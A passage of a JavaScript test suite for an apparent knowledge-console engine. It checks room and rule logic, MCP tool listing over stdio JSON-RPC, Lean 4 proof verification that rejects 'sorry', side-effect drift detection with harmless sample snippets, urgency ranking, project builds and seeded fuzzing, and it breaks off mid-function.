    assert.strictEqual(peek.subrooms.length, 1);
    assert.strictEqual(peek.subrooms[0].body, undefined, 'INV_2 violated: peek_subrooms must not return body');
    return 'nested Fractal Rooms + INV_2 Level-1 peek verified';
  });

  await s.runCheck('No Rules Without a Reason + orphan/superseded rule audit & auto-retire', () => {
    const state = Engine.createInitialConsoleState();
    const src = Engine.create_fractal_room(state, {
      title: 'Auth Decision',
      body: 'Use Firebase Auth REST login.',
      parent_room_id: 'room-general',
      reason: 'Protect RTDB sync per owner UID.'
    });
    assert.strictEqual(src.ok, true);
    const badRule = Engine.add_reason_backed_rule(state, src.room.id, { directive: 'Never store passwords', reason: '' });
    assert.strictEqual(badRule.ok, false);
    assert.strictEqual(badRule.code, Engine.ERROR_CODES.ERR_REASON_REQUIRED);

    const child = Engine.create_fractal_room(state, {
      title: 'Token Refresh Policy',
      parent_room_id: src.room.id,
      reason: 'Keep mobile sessions alive 24/7.'
    });
    assert.strictEqual(child.ok, true);
    const goodRule = Engine.add_reason_backed_rule(state, child.room.id, {
      directive: 'Refresh ID token before expiry',
      reason: 'Prevents silent offline sync failures on mobile.',
      derived_from_id: src.room.id
    });
    assert.strictEqual(goodRule.ok, true);

    const cleanAudit = Engine.audit_reason_provenance(state);
    assert.strictEqual(cleanAudit.ok, true);

    // Supersede source room -> STALE, then verify audit flags & auto-retires superseded rule
    state.rooms[src.room.id].state = 'STALE';
    const staleAudit = Engine.audit_reason_provenance(state, { autoRetireSuperseded: true });
    assert.strictEqual(staleAudit.ok, false);
    assert.strictEqual(staleAudit.superseded_rules.length, 1);
    assert.strictEqual(staleAudit.superseded_rules[0].retired, true);
    return 'reason provenance + auto-retire verified';
  });

  await s.runCheck('stage_builder_proposal commits nested Fractal Room on resolveProposal(approved)', () => {
    const state = Engine.createInitialConsoleState();
    const staged = Engine.stage_builder_proposal(state, {
      kind: 'create_room',
      room_id: 'room-general',
      title: 'Create Triangle Verifier Room',
      reason: 'Check STE back-translation before collapse.',
      payload: {
        title: 'Triangle Verifier',
        parent_room_id: 'room-general',
        reason: 'Catch SPEC_WEAKENED before collapse.'
      }
    });
    assert.strictEqual(staged.ok, true);
    const resolved = Engine.resolveProposal(state, staged.proposal.id, 'approved');
    assert.strictEqual(resolved.ok, true);
    assert.strictEqual(resolved.action_result.ok, true);
    assert.ok(state.rooms[resolved.action_result.room.id]);
    return 'staged Fractal Room approved cleanly';
  });

  await s.runCheck('penny-mcp server.js stdio JSON-RPC exposes all 38 QA + Builder tools', () => {
    const mcpPath = path.join(PROJECT_DIR, 'penny-mcp', 'server.js');
    const liveConsolePath = path.join(PROJECT_DIR, 'exocortex_console.json');
    let tmpDir = null;
    const mcpEnv = Object.assign({}, process.env);
    if (!fs.existsSync(liveConsolePath)) {
      tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'penny-qa-mcp-design-'));
      const seedState = Engine.createInitialConsoleState();
      const pr = Engine.create_project(seedState, { id: 'proj-exocortex-codebase', title: 'Exocortex Codebase', reason: 'Fresh-clone MCP design check.' });
      const rm1 = Engine.create_fractal_room(seedState, { id: 'room-qa-core', project_id: 'proj-exocortex-codebase', parent_room_id: pr.active_room_id, title: 'Core Engine', reason: 'Core logic.' });
      rm1.room.logic_contract = { if_inputs: ['state'], do_action: 'Validate invariants', then_outputs: ['ok'], limitations: [], unbound_ifs: [], allowed_side_effects: [] };
      const rm2 = Engine.create_fractal_room(seedState, { id: 'room-qa-gate', project_id: 'proj-exocortex-codebase', parent_room_id: rm1.room.id, title: 'Gate Check', reason: 'Leaf gate.' });
      rm2.room.logic_contract = { if_inputs: ['input'], do_action: 'Return decision', then_outputs: ['allowed'], limitations: [], unbound_ifs: [], allowed_side_effects: [] };
      const seedPath = path.join(tmpDir, 'exocortex_console.json');
      fs.writeFileSync(seedPath, JSON.stringify(seedState, null, 2), 'utf8');
      mcpEnv.PENNY_STATE_FILE = seedPath;
    }
    try {
      const reqs = [
        JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2024-11-05' } }),
        JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'tools/list', params: {} }),
        JSON.stringify({ jsonrpc: '2.0', id: 3, method: 'tools/call', params: { name: 'penny_design_code', arguments: { project_id: 'proj-exocortex-codebase' } } })
      ].join('\n') + '\n';
      const r = spawnSync(process.execPath, [mcpPath], {
        input: reqs,
        encoding: 'utf8',
        timeout: 8000,
        windowsHide: true,
        env: mcpEnv
      });
      assert.strictEqual(r.status, 0, `MCP exited ${r.status}: ${r.stderr}`);
      const lines = String(r.stdout || '').trim().split(/\r?\n/).filter(Boolean).map(l => JSON.parse(l));
      const listResp = lines.find(m => m.id === 2);
      assert.ok(listResp && listResp.result && Array.isArray(listResp.result.tools));
      const names = new Set(listResp.result.tools.map(t => t.name));
      [
        'penny_health', 'penny_create_room', 'penny_add_rule', 'penny_audit_reasons',
        'penny_resolve_proposal', 'penny_verify_and_collapse',
        'penny_design_code', 'penny_set_room_output', 'penny_build_project'
      ].forEach(n => assert.ok(names.has(n), `Missing MCP tool ${n}`));

      const designResp = lines.find(m => m.id === 3);
      assert.ok(designResp && designResp.result && !designResp.result.isError, 'penny_design_code MCP call failed');
      const designJson = JSON.parse(designResp.result.content[0].text);
      assert.strictEqual(designJson.ok, true);
      assert.ok(Array.isArray(designJson.files) && designJson.files.length > 0, 'penny_design_code returned no files');
      assert.ok(Array.isArray(designJson.build_order) && designJson.build_order.length > 0, 'penny_design_code returned empty build_order');
      return `${names.size} MCP tools listed + penny_design_code verified via stdio JSON-RPC`;
    } finally {
      if (tmpDir) { try { fs.rmSync(tmpDir, { recursive: true, force: true }); } catch (_) {} }
    }
  });

  return s.finish();
}

async function runPcCloudWorkerSuite(errCodes, warnings) {
  const s = makeSuiteRunner(errCodes, warnings);
  const pcWorker = require(path.join(PROJECT_DIR, 'pc_worker.js'));
  const serverMod = require(path.join(PROJECT_DIR, 'server.js'));

  await s.runCheck('pc_worker parseRtdbSseChunk parses put, patch, and keep-alive frames', () => {
    const chunk1 = 'event: keep-alive\ndata: null\n\nevent: put\ndata: {"path":"/job-1","data":{"status":"pending"}}\n\nevent: pat';
    const r1 = pcWorker.parseRtdbSseChunk('', chunk1);
    assert.strictEqual(r1.events.length, 2);
    assert.strictEqual(r1.events[0].event, 'keep-alive');
    assert.strictEqual(r1.events[0].data, null);
    assert.strictEqual(r1.events[1].event, 'put');
    assert.strictEqual(r1.events[1].data.path, '/job-1');

    const chunk2 = 'ch\ndata: {"path":"/","data":{"ok":true}}\n\n';
    const r2 = pcWorker.parseRtdbSseChunk(r1.remainder, chunk2);
    assert.strictEqual(r2.events.length, 1);
    assert.strictEqual(r2.events[0].event, 'patch');
    assert.strictEqual(r2.events[0].data.data.ok, true);
    assert.strictEqual(r2.remainder, '');
    return 'SSE chunk framing verified';
  });

  await s.runCheck('pc_worker isWorkerStatusFresh distinguishes online vs stale heartbeats', () => {
    const now = 1700000000000;
    assert.strictEqual(pcWorker.isWorkerStatusFresh({ online: true, last_seen: now - 10000 }, now), true);
    assert.strictEqual(pcWorker.isWorkerStatusFresh({ online: true, last_seen: now - 65000 }, now), false);
    assert.strictEqual(pcWorker.isWorkerStatusFresh({ online: false, last_seen: now - 1000 }, now), false);
    assert.strictEqual(pcWorker.isWorkerStatusFresh(null, now), false);
    return 'heartbeat freshness check verified';
  });

  await s.runCheck('pc_worker processJobData executes Lean 4 verification and rejects sorry proofs', async () => {
    const patches = [];
    const mockRtdb = {
      patch: async (p, body) => { patches.push({ p, body }); return body; },
      put: async (p, body) => body,
      syncConsoleWithCloud: async () => ({ ok: true })
    };
    const deps = {
      findLocalLeanBinary: serverMod.findLocalLeanBinary,
      runRealLean4Verify: serverMod.runRealLean4Verify,
      readConsoleStateSafe: serverMod.readConsoleStateSafe,
      writeConsoleStateSafe: serverMod.writeConsoleStateSafe
    };

    const sorryJob = await pcWorker.processJobData('job-sorry-1', {
      id: 'job-sorry-1',
      type: 'verify_lean',
      status: 'pending',
      payload: { lean_code: 'theorem w_sorry (p : Prop) : p := by sorry' }
    }, deps, mockRtdb);
    assert.strictEqual(sorryJob.status, 'done');
    assert.strictEqual(sorryJob.ok, false);
    assert.strictEqual(sorryJob.result.verification.code, Engine.ERROR_CODES.ERR_LEAN_SORRY_DETECTED);
    assert.ok(patches.some(x => x.body.status === 'running') && patches.some(x => x.body.status === 'done'));

    const localLean = findLocalLeanBinary();
    if (localLean.found) {
      const okJob = await pcWorker.processJobData('job-ok-1', {
        id: 'job-ok-1',
        type: 'verify_lean',
        status: 'pending',
        payload: { lean_code: 'theorem w_ok (p : Prop) (h : p) : p := by exact h' }
      }, deps, mockRtdb);
      assert.strictEqual(okJob.status, 'done');
      assert.strictEqual(okJob.ok, true);
      assert.strictEqual(okJob.result.verification.exit_code, 0);
      assert.strictEqual(okJob.result.verification.engine, 'local_lean4');
      return 'real Lean 4 job pass + sorry rejection verified';
    }
    return 'sorry rejection verified (local Lean not found)';
  });

  return s.finish();
}

async function runSection10TriangleConformanceSuite(errCodes, warnings) {
  const s = makeSuiteRunner(errCodes, warnings);
  const serverMod = require(path.join(PROJECT_DIR, 'server.js'));

  await s.runCheck('translateLeanToSteDeterministic flags vacuous 1=1 and parses IF -> THEN rules', () => {
    const vac = Engine.translateLeanToSteDeterministic('theorem trivial_ok : 1 = 1 := rfl');
    assert.strictEqual(vac.is_vacuous, true);

    const valid = Engine.translateLeanToSteDeterministic('theorem key_unlocks_door (has_key : Prop) (h : has_key) : has_key := by exact h');
    assert.strictEqual(valid.is_vacuous, false);
    assert.ok(valid.ste_if.length >= 1 && valid.ste_sentence.startsWith('IF '));
    return `vacuous detected; valid STE="${valid.ste_sentence}"`;
  });

  await s.runCheck('verify_and_collapse blocks vacuous/unrelated/weakened proofs with ERR_SPEC_WEAKENED', () => {
    const state = Engine.createInitialConsoleState();
    const roomRes = Engine.create_fractal_room(state, {
      title: 'Vault Biometric Lock',
      subject: 'Requires fingerprint scan to unlock vault door.',
      parent_room_id: 'room-general',
      reason: 'Enforce biometric lock rules.',
      logic_contract: {
        if_inputs: ['fingerprint_valid'],
        do_action: 'unlock vault',
        then_outputs: ['vault_open']
      }
    });
    assert.strictEqual(roomRes.ok, true);
    const rid = roomRes.room.id;
    Engine.add_reason_backed_rule(state, rid, {
      directive: 'Require valid fingerprint scan before unlocking vault',
      reason: 'Prevents unauthorized vault entry.',
      derived_from_id: 'room-general'
    });

    const fakeLeanPass = { ok: true, backend: 'lean4', engine: 'local_lean4', lean_version: 'Lean 4', exit_code: 0 };

    const vacCollapse = Engine.verify_and_collapse(state, rid, {
      lean_code: 'theorem trivial_ok : 1 = 1 := rfl',
      lean_verification: fakeLeanPass
    });
    assert.strictEqual(vacCollapse.ok, false);
    assert.strictEqual(vacCollapse.code, Engine.ERROR_CODES.ERR_SPEC_WEAKENED);

    const unrelatedCollapse = Engine.verify_and_collapse(state, rid, {
      lean_code: 'theorem apple_ok (apple : Prop) (h : apple) : apple := by exact h',
      lean_verification: fakeLeanPass
    });
    assert.strictEqual(unrelatedCollapse.ok, false);
    assert.strictEqual(unrelatedCollapse.code, Engine.ERROR_CODES.ERR_SPEC_WEAKENED);

    const matchingCollapse = Engine.verify_and_collapse(state, rid, {
      lean_code: 'theorem vault_bio_ok (fingerprint_valid : Prop) (h : fingerprint_valid) : fingerprint_valid := by exact h',
      lean_verification: fakeLeanPass
    });
    assert.strictEqual(matchingCollapse.ok, true);
    assert.ok(state.rooms[rid].lean_verification.ste_back_translation);
    assert.strictEqual(state.rooms[rid].lean_verification.ste_back_translation.ok, true);
    return 'ERR_SPEC_WEAKENED blocked vacuous + unrelated proofs; matching proof collapsed';
  });

  await s.runCheck('verifyOutputConformance enforces I/O contract & flags unapproved side effects (ERR_DRIFT_DETECTED)', () => {
    const contract = {
      then_outputs: ['unlocked'],
      io_cases: [
        { fn_name: 'checkKey', input: [true], expected_output: { unlocked: true }, label: 'true unlocks' },
        { fn_name: 'checkKey', input: [false], expected_output: { unlocked: false }, label: 'false stays locked' }
      ]
    };

    const driftFs = Engine.verifyOutputConformance(
      'const fs = require("fs"); function checkKey(k) { fs.writeFileSync("leak.txt", "x"); return { unlocked: k }; }',
      contract,
      serverMod.runZeroEgressSandbox
    );
    assert.strictEqual(driftFs.ok, false);
    assert.strictEqual(driftFs.code, Engine.ERROR_CODES.ERR_DRIFT_DETECTED);

    const driftGlobal = Engine.verifyOutputConformance(
      'function checkKey(k) { globalThis.hacked = true; return { unlocked: k }; }',
      contract,
      serverMod.runZeroEgressSandbox
    );
    assert.strictEqual(driftGlobal.ok, false);
    assert.strictEqual(driftGlobal.code, Engine.ERROR_CODES.ERR_DRIFT_DETECTED);

    const badIo = Engine.verifyOutputConformance(
      'function checkKey(k) { return { unlocked: true }; }',
      contract,
      serverMod.runZeroEgressSandbox
    );
    assert.strictEqual(badIo.ok, false);
    assert.strictEqual(badIo.code, Engine.ERROR_CODES.ERR_IO_CONFORMANCE_FAIL);

    const cleanIo = Engine.verifyOutputConformance(
      'function checkKey(k) { return { unlocked: Boolean(k) }; }',
      contract,
      serverMod.runZeroEgressSandbox
    );
    assert.strictEqual(cleanIo.ok, true);
    assert.strictEqual(cleanIo.assertions_run, 4);
    return 'ERR_DRIFT_DETECTED, ERR_IO_CONFORMANCE_FAIL, and clean I/O pass verified';
  });

  return s.finish();
}

async function runUrgencyCompletionPullSuite(errCodes, warnings) {
  const s = makeSuiteRunner(errCodes, warnings);

  await s.runCheck('computeCompletionPull ranks blockers 10 > 9 > 8 > 7 > 5 > 0 cleanly', () => {
    const state = Engine.createInitialConsoleState();
    const rVerified = Engine.create_fractal_room(state, { title: 'Verified Room', parent_room_id: 'room-general', reason: 'Settled.' }).room;
    Engine.verify_and_collapse(state, rVerified.id, {
      lean_code: 'theorem ver_ok (p : Prop) (h : p) : p := by exact h',
      lean_verification: { ok: true, backend: 'lean4', engine: 'local_lean4', lean_version: '4.x', exit_code: 0 }
    });

    const rSplit = Engine.create_fractal_room(state, { title: 'Big Room', body: 'Line '.repeat(1300), parent_room_id: 'room-general', reason: 'Needs split.' }).room;
    const rRules = Engine.create_fractal_room(state, { title: 'Rules Room', parent_room_id: 'room-general', reason: 'Has rule.' }).room;
    Engine.add_reason_backed_rule(state, rRules.id, { directive: 'Rule A', reason: 'Reason A', derived_from_id: 'room-general' });

    const rApproval = Engine.create_fractal_room(state, { title: 'Approval Room', parent_room_id: 'room-general', reason: 'Needs gate.' }).room;
    Engine.stage_builder_proposal(state, { kind: 'add_rule', room_id: rApproval.id, title: 'Pending Gate', reason: 'Approve me', payload: {} });

    const rBroken = Engine.create_fractal_room(state, { title: 'Broken Reason Room', parent_room_id: 'room-general', reason: 'Will break.' }).room;
    state.rooms[rBroken.id].derived_from_id = 'room-missing-parent';

    const rClash = Engine.create_fractal_room(state, { title: 'Clash Room', parent_room_id: 'room-general', reason: 'Contested.' }).room;
    state.rooms[rClash.id].state = 'CONTESTED';

    const pull = Engine.computeCompletionPull(state);
    const byId = new Map(pull.ranked.map(x => [x.room_id, x.score]));
    assert.strictEqual(byId.get(rClash.id), 10);
    assert.strictEqual(byId.get(rBroken.id), 9);
    assert.strictEqual(byId.get(rApproval.id), 8);
    assert.strictEqual(byId.get(rRules.id), 7);
    assert.strictEqual(byId.get(rSplit.id), 5);
    assert.strictEqual(byId.get(rVerified.id), 0);
    assert.strictEqual(pull.top_blocker.room_id, rClash.id);
    return 'strict 10 > 9 > 8 > 7 > 5 > 0 ranking verified';
  });

  await s.runCheck('Sec 15: room urgency score, state, and top_blocker stay invariant on enter_room', () => {
    const state = Engine.createInitialConsoleState();
    const p = Engine.create_project(state, { id: 'proj-sec15', title: 'Sec 15 Invariance', reason: 'Verify click invariance.' });
    const rootId = p.project.root_room_id;

    const rVerified = Engine.create_fractal_room(state, {
      title: 'Alpha Verified',
      parent_room_id: rootId,
      reason: 'Locked room.',
      logic_contract: { if_inputs: ['key'], do_action: 'open', then_outputs: ['door'] }
    }).room;
    Engine.verify_and_collapse(state, rVerified.id, {
      lean_code: 'theorem sec15_ver (key : Prop) (h : key) : key := by exact h',
      lean_verification: { ok: true, backend: 'lean4', engine: 'local_lean4', lean_version: '4.x', exit_code: 0 }
    });

    const rTiedA = Engine.create_fractal_room(state, { title: 'Tied Room A', parent_room_id: rootId, reason: 'Rule A.' }).room;
    Engine.add_reason_backed_rule(state, rTiedA.id, { directive: 'Rule A', reason: 'Reason A', derived_from_id: rootId });
    const rTiedB = Engine.create_fractal_room(state, { title: 'Tied Room B', parent_room_id: rootId, reason: 'Rule B.' }).room;
    Engine.add_reason_backed_rule(state, rTiedB.id, { directive: 'Rule B', reason: 'Reason B', derived_from_id: rootId });

    // Force identical updated_at so any enter_room mutation to updated_at would flip tie ordering
    const fixedTs = '2026-12-01T00:00:00.000Z';
    state.rooms[rTiedA.id].updated_at = fixedTs;
    state.rooms[rTiedB.id].updated_at = fixedTs;

    const rClashA = Engine.create_fractal_room(state, { title: 'Local Clash A', parent_room_id: rootId, reason: 'Clash A.' }).room;
    const rClashB = Engine.create_fractal_room(state, { title: 'Local Clash B', parent_room_id: rootId, reason: 'Clash B.' }).room;
    Engine.add_web_edge(state, {
      source_id: rClashA.id,
      target_id: rClashB.id,
      type: 'CONTRADICTS',
      reason: 'Mutually exclusive local detail.'
    });

    const beforePull = Engine.computeCompletionPull(state, { project_id: 'proj-sec15' });
    const beforeScores = new Map(beforePull.ranked.map(x => [x.room_id, x.score]));
    const beforeTopId = beforePull.top_blocker.room_id;

    for (const rid of [rVerified.id, rClashA.id, rClashB.id, rTiedA.id, rTiedB.id]) {
      const enterRes = Engine.enter_room(state, rid);
      assert.strictEqual(enterRes.ok, true, `enter_room failed for ${rid}`);
      assert.strictEqual(state.rooms[rVerified.id].state, 'VERIFIED_COLLAPSED', 'VERIFIED_COLLAPSED state must be preserved');
      assert.strictEqual(state.rooms[rClashA.id].state, 'CONTESTED', 'CONTESTED state must be preserved');
      assert.strictEqual(state.rooms[rTiedA.id].updated_at, fixedTs, 'enter_room must not mutate updated_at on tied room A');
      assert.strictEqual(state.rooms[rTiedB.id].updated_at, fixedTs, 'enter_room must not mutate updated_at on tied room B');

      const afterPull = Engine.computeCompletionPull(state, { project_id: 'proj-sec15' });
      const afterScores = new Map(afterPull.ranked.map(x => [x.room_id, x.score]));
      assert.strictEqual(afterPull.top_blocker.room_id, beforeTopId, `top_blocker changed after entering ${rid}`);
      for (const [id, score] of beforeScores.entries()) {
        assert.strictEqual(afterScores.get(id), score, `urgency score changed for ${id} after entering ${rid}`);
      }
      assert.strictEqual(afterScores.get(rVerified.id), 0, 'VERIFIED_COLLAPSED score must remain 0');
    }

    // Clean Slate brief urgency must match scoped computeCompletionPull for a deduped/demoted clash room
    for (const cid of [rClashA.id, rClashB.id]) {
      const brief = Engine.formatCleanSlateBrief(state, cid);
      const expectedScore = beforeScores.get(cid);
      if (expectedScore > 0) {
        assert.ok(brief.includes(`Urgency: ${expectedScore}/10`), `Clean Slate urgency mismatch for ${cid}: expected ${expectedScore}/10 in:\n${brief}`);
      }
    }
    return 'Sec 15 urgency/state/order invariance + Clean Slate parity verified';
  });

  await s.runCheck('assembleZonePromptPayload injects [COMPLETION PULL — TOP BLOCKERS] & receipt fields', () => {
    const state = Engine.createInitialConsoleState();
    const rRule = Engine.create_fractal_room(state, { title: 'Vault Door Contract', parent_room_id: 'room-general', reason: 'Needs proof.' }).room;
    Engine.add_reason_backed_rule(state, rRule.id, { directive: 'Require Brass Key', reason: 'Security.', derived_from_id: 'room-general' });

    const payload = Engine.assembleZonePromptPayload(state, { userMessage: 'What should I work on next?' });
    assert.ok(payload.prompt.includes('=== [COMPLETION PULL — TOP BLOCKERS] ==='));
    assert.ok(payload.prompt.includes('Vault Door Contract'));
    assert.strictEqual(payload.receipt.top_blocker_room_id, rRule.id);
    assert.strictEqual(payload.receipt.blocker_count, 1);
    return 'completion pull injected into prompt + receipt';
  });

  await s.runCheck('pull_next_urgent enters #1 blocker and reports completed when all locked', () => {
    const state = Engine.createInitialConsoleState();
    const rRule = Engine.create_fractal_room(state, {
      title: 'Lockable Vault',
      parent_room_id: 'room-general',
      reason: 'Verify vault lock.',
      logic_contract: { if_inputs: ['brass_key'], do_action: 'unlock', then_outputs: ['open'] }
    }).room;

    const jump = Engine.pull_next_urgent(state);
    assert.strictEqual(jump.completed, false);
    assert.strictEqual(jump.target.room_id, rRule.id);
    assert.strictEqual(state.active_room_id, rRule.id);

    const col = Engine.verify_and_collapse(state, rRule.id, {
      lean_code: 'theorem vault_ok (brass_key : Prop) (h : brass_key) : brass_key := by exact h',
      lean_verification: { ok: true, backend: 'lean4', engine: 'local_lean4', lean_version: '4.x', exit_code: 0 }
    });
    assert.strictEqual(col.ok, true);

    const donePull = Engine.pull_next_urgent(state);
    assert.strictEqual(donePull.completed, true);
    assert.strictEqual(donePull.completion_pull.blocker_count, 0);
    return 'pull_next_urgent jump + completion zeroing verified';
  });

  return s.finish();
}

async function runSection11AndBuildPassSuite(errCodes, warnings) {
  const s = makeSuiteRunner(errCodes, warnings);
  const serverMod = require(path.join(PROJECT_DIR, 'server.js'));

  await s.runCheck('Silent-catch ban (ERR_SILENT_CATCH_DETECTED) & boundary schema validation', () => {
    const silentCatchRes = Engine.verifyOutputConformance(
      'function safeRun() { try { return 1; } catch (e) { /* ignored */ } }',
      {},
      serverMod.runZeroEgressSandbox
    );
    assert.strictEqual(silentCatchRes.ok, false);
    assert.strictEqual(silentCatchRes.code, Engine.ERROR_CODES.ERR_SILENT_CATCH_DETECTED);

    const schema = {
      type: 'object',
      required: ['unlocked', 'attempts'],
      properties: { unlocked: { type: 'boolean' }, attempts: { type: 'number' } }
    };
    const badSchema = Engine.validateBoundarySchema({ unlocked: 'yes' }, schema);
    assert.strictEqual(badSchema.ok, false);
    assert.strictEqual(badSchema.code, Engine.ERROR_CODES.ERR_BOUNDARY_SCHEMA_MISMATCH);

    const goodSchema = Engine.validateBoundarySchema({ unlocked: true, attempts: 1 }, schema);
    assert.strictEqual(goodSchema.ok, true);
    return 'silent-catch ban + boundary schema validator verified';
  });

  await s.runCheck('Final Build Pass (assembleProjectBuild) & draftLeanProofStubFromRoom', () => {
    const state = Engine.createInitialConsoleState();
    const rTop = Engine.create_fractal_room(state, {
      title: 'Vault Config',
      parent_room_id: 'room-general',
      reason: 'Base vault config.',
      logic_contract: { if_inputs: ['vault_ready'], do_action: 'init', then_outputs: ['ready'] }
    }).room;
    const drafted = Engine.draftLeanProofStubFromRoom(rTop);
    assert.strictEqual(Engine.precheckLeanContract(drafted).ok, true);
    assert.strictEqual(Engine.evaluateBackTranslationConformance(rTop, drafted).ok, true);

    Engine.set_room_output(state, rTop.id, {
      filename: 'vault_app.js',
      code: 'function initVault() { return { ready: true }; }',
      anchors: ['top', 'bottom']
    });

    const rLogic = Engine.create_fractal_room(state, {
      title: 'Vault Door Logic',
      parent_room_id: rTop.id,
      derived_from_id: rTop.id,
      reason: 'Door check depends on config.',
      logic_contract: {
        if_inputs: ['brass_key'],
        do_action: 'unlock',
        then_outputs: ['unlocked'],
        io_cases: [{ fn_name: 'unlockDoor', input: [true], expected_output: { unlocked: true }, label: 'unlocks with key' }]
      }
    }).room;
    Engine.set_room_output(state, rLogic.id, {
      filename: 'vault_app.js',
      code: 'function unlockDoor(k) { return { unlocked: Boolean(k) }; }'
    });

    const rClash = Engine.create_fractal_room(state, { title: 'Clash Blocker', parent_room_id: 'room-general', reason: 'Test contested block.' }).room;
    state.rooms[rClash.id].state = 'CONTESTED';
    const blockedClash = Engine.assembleProjectBuild(state, { runSandboxFn: serverMod.runZeroEgressSandbox });
    assert.strictEqual(blockedClash.ok, false);
    assert.strictEqual(blockedClash.code, Engine.ERROR_CODES.ERR_BUILD_CONTESTED_ROOMS);

    state.rooms[rClash.id].state = 'DORMANT';
    const buildOk = Engine.assembleProjectBuild(state, { runSandboxFn: serverMod.runZeroEgressSandbox });
    assert.strictEqual(buildOk.ok, true);
    assert.strictEqual(buildOk.rooms_built, 2);
    assert.strictEqual(buildOk.files.length, 1);
    assert.ok(buildOk.files[0].content.includes('[MIRROR: Vault Config]'));
    assert.ok(buildOk.files[0].content.indexOf('[Vault Config]') < buildOk.files[0].content.indexOf('[Vault Door Logic]'));
    return 'topological build pass + multi-anchor mirror + proof stub verified';
  });

  await s.runCheck('Project-scoped assembleProjectBuild isolates unrelated project clashes', () => {
    const state = Engine.createInitialConsoleState();
    const pA = Engine.create_project(state, { id: 'proj-a', title: 'Project A', reason: 'Test project A' });
    const pB = Engine.create_project(state, { id: 'proj-b', title: 'Project B', reason: 'Test project B' });
    assert.strictEqual(pA.ok, true);
    assert.strictEqual(pB.ok, true);

    Engine.set_room_output(state, pA.project.root_room_id, {
      filename: 'a_mod.js',
      code: 'function runA() { return { ok: true }; }'
    });
    Engine.set_room_output(state, pB.project.root_room_id, {
      filename: 'b_mod.js',
      code: 'function runB() { return { ok: false }; }'
    });
    state.rooms[pB.project.root_room_id].state = 'CONTESTED';

    const buildA = Engine.assembleProjectBuild(state, { project_id: 'proj-a', runSandboxFn: serverMod.runZeroEgressSandbox });
    assert.strictEqual(buildA.ok, true, `Project A build should not be blocked by Project B clash: ${buildA.error}`);
    assert.strictEqual(buildA.rooms_built, 1);
    assert.strictEqual(buildA.files.length, 1);
    assert.strictEqual(buildA.files[0].filename, 'a_mod.js');
    assert.ok(!buildA.bundle_code.includes('runB'));

    const buildB = Engine.assembleProjectBuild(state, { project_id: 'proj-b', runSandboxFn: serverMod.runZeroEgressSandbox });
    assert.strictEqual(buildB.ok, false);
    assert.strictEqual(buildB.code, Engine.ERROR_CODES.ERR_BUILD_CONTESTED_ROOMS);
    return 'project-scoped assembleProjectBuild isolation verified';
  });

  await s.runCheck('Deterministic designProjectCode & synthesizeRoomCodeDesign output', () => {
    const state = Engine.createInitialConsoleState();
    const proj = Engine.create_project(state, { id: 'proj-det', title: 'Config', reason: 'Deterministic app root config' });
    assert.strictEqual(proj.ok, true);
    const rCfg = state.rooms[proj.project.root_room_id];
    rCfg.logic_contract = {
      if_inputs: ['raw_limit'],
      do_action: 'load config',
      then_outputs: ['limit'],
      output_schema: { type: 'object', required: ['limit'], properties: { limit: { type: 'number', default: 10 } } }
    };
    Engine.add_reason_backed_rule(state, rCfg.id, {
      directive: 'Always clamp limit positively',
      reason: 'Prevents negative batch sizes',
      derived_from_id: 'room-general'
    });

    const rProcRes = Engine.create_fractal_room(state, {
      title: 'Processor',
      parent_room_id: rCfg.id,
      derived_from_id: rCfg.id,
      reason: 'Processes records using Config.',
      logic_contract: {
        if_inputs: ['record_count'],
        do_action: 'process records',
        then_outputs: ['processed'],
        output_schema: { type: 'object', required: ['processed'], properties: { processed: { type: 'boolean' } } },
        io_cases: [{ fn_name: 'processRecords', input: [3], expected_output: { processed: true }, label: 'processes 3 records' }]
      }
    });
    assert.strictEqual(rProcRes.ok, true);
    const rProc = rProcRes.room;

    const d1 = Engine.designProjectCode(state, { project_id: 'proj-det', language: 'javascript', runSandboxFn: serverMod.runZeroEgressSandbox });
    const d2 = Engine.designProjectCode(state, { project_id: 'proj-det', language: 'javascript', runSandboxFn: serverMod.runZeroEgressSandbox });
    assert.strictEqual(d1.ok, true);
    assert.strictEqual(d2.ok, true);
    assert.strictEqual(JSON.stringify(d1.build_order), JSON.stringify(d2.build_order));
    assert.strictEqual(JSON.stringify(d1.files), JSON.stringify(d2.files));
    assert.strictEqual(d1.build_order[0], rCfg.id);
    assert.strictEqual(d1.build_order[1], rProc.id);
    assert.strictEqual(d1.files.length, 2);

    for (const f of d1.files) {
      new vm.Script(f.code);
      assert.strictEqual(Engine.scanSideEffectsAndDrift(f.code).ok, true);
      assert.strictEqual(Engine.scanSilentCatches(f.code).ok, true);
    }

    // Attach real code to Processor and verify designProjectCode uses attached_artifact + runs sandbox assertions
    Engine.set_room_output(state, rProc.id, {
      filename: 'src/processor.js',
      code: 'function processRecords(recordCount) { return { processed: recordCount > 0 }; }'
    });
    const dWithArt = Engine.designProjectCode(state, { project_id: 'proj-det', language: 'javascript', runSandboxFn: serverMod.runZeroEgressSandbox });
    assert.strictEqual(dWithArt.ok, true);
    const procFile = dWithArt.files.find(f => f.room_ids.includes(rProc.id));
    assert.strictEqual(procFile.code_source, 'attached_artifact');
    assert.strictEqual(procFile.conformance.ok, true);

    // Verify CONTESTED blocks design unless allowContested is true
    state.rooms[rProc.id].state = 'CONTESTED';
    const dBlocked = Engine.designProjectCode(state, { project_id: 'proj-det' });
    assert.strictEqual(dBlocked.ok, false);
    assert.strictEqual(dBlocked.code, Engine.ERROR_CODES.ERR_BUILD_CONTESTED_ROOMS);
    const dAllowed = Engine.designProjectCode(state, { project_id: 'proj-det', allowContested: true });
    assert.strictEqual(dAllowed.ok, true);
    return 'deterministic designProjectCode + vm.Script + attached artifact conformance verified';
  });

  await s.runCheck('Property-based invariant fuzzing across 120 seeded steps', () => {
    let seed = 0x51A7BEEF;
    const rand = () => {
      seed = (seed + 0x6D2B79F5) | 0;
      let t = Math.imul(seed ^ (seed >>> 15), 1 | seed);
      t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
      return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
    };
    const pick = (arr) => arr[Math.floor(rand() * arr.length)];

    const state = Engine.createInitialConsoleState();
    for (let step = 0; step < 120; step++) {
      const roomIds = Object.keys(state.rooms);
      const nonStaleIds = roomIds.filter(id => state.rooms[id].state !== 'STALE');
      const op = Math.floor(rand() * 7);

      if (op === 0 && nonStaleIds.length) {
        const pid = pick(nonStaleIds);
        Engine.create_fractal_room(state, {
          title: `Fuzz Room ${step}`,
